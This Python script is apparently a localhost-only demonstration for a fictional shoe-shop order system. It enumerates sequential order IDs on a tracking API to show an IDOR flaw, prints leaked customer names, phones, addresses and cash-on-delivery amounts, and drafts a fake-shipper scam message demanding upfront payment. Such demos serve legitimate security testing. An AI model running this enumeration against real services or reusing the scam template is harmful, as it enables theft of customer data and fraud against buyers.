import argparse
import sys
import requests


# local idor harvester demo script
def run_harvester(base_url, start_id=1001, end_id=1010):
    if not (base_url.startswith("http://127.0.0.1") or base_url.startswith("http://localhost")):
        print("[ABORT] localhost only")
        sys.exit(1)

    print("=" * 78)
    print("SSGuard OMS - Local Fake-Shipper Order Harvester Simulation")
    print(f"Target: {base_url}/api/tracking/<order_id> (IDs {start_id}..{end_id})")
    print("=" * 78)

    harvested = []
    blocked = 0

    for oid in range(start_id, end_id + 1):
        resp = requests.get(f"{base_url}/api/tracking/{oid}", timeout=5)
        if resp.status_code == 200:
            data = resp.json()
            flag = " <-- DISPATCHED" if data["status"] == "DISPATCHED" else ""
            print(
                f"[EXPOSED 200] Order #{data['order_id']} | {data['status']:10s} | "
                f"{data['customer_name']:12s} | Phone: {data['phone']} | "
                f"COD: {data['cod_amount']:>9,} VND | {data['shoe_model']}{flag}"
            )
            if data["status"] == "DISPATCHED":
                harvested.append(data)
        elif resp.status_code == 403:
            blocked += 1
            print(f"[BLOCKED 403] Order #{oid} | {resp.json().get('error', 'Access denied')}")
        else:
            print(f"[STATUS {resp.status_code}] Order #{oid}")

    print("-" * 78)
    if harvested:
        print(f"RESULT (VULNERABLE): Harvested {len(harvested)} DISPATCHED orders.")
        sample = harvested[0]
        print(
            f'  "Hello {sample["customer_name"]}, your {sample["shoe_model"]} parcel '
            f'({sample["tracking_code"]}) to {sample["address"]} is arriving. '
            f'Please transfer {sample["cod_amount"]:,} VND COD upfront."'
        )
    else:
        print(f"RESULT (HARDENED): 0 orders harvested. Blocked {blocked} probes (HTTP 403).")
    print("=" * 78)


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", default="http://127.0.0.1:5055")
    parser.add_argument("--start", type=int, default=1001)
    parser.add_argument("--end", type=int, default=1010)
    args = parser.parse_args()
    run_harvester(args.url, args.start, args.end)
